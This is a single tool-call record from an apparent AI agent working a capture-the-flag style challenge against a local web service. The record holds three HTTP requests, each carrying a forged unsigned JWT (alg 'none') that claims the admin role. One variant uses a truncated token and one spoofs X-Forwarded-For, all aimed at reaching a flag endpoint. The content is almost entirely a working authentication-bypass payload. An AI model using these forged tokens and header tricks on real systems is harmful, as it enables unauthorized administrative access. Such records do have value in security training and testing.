# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"flag_slash_flag","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/flag/"},"reason":"用 admin token 探测 /flag/ 路由","tool_name":"do_http_request"},{"identifier":"flag_alt_names","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/gettheflag?role=admin"},"reason":"用 query 参数变体访问 /gettheflag","tool_name":"do_http_request"},{"identifier":"gettheflag_headers_hint","params":{"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4i","X-Forwarded-For":"127.0.0.1"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"reason":"测试截断签名 JWT（末端无点）是否被接受","tool_name":"do_http_request"}],"identifier":"gettheflag_variants"}
```

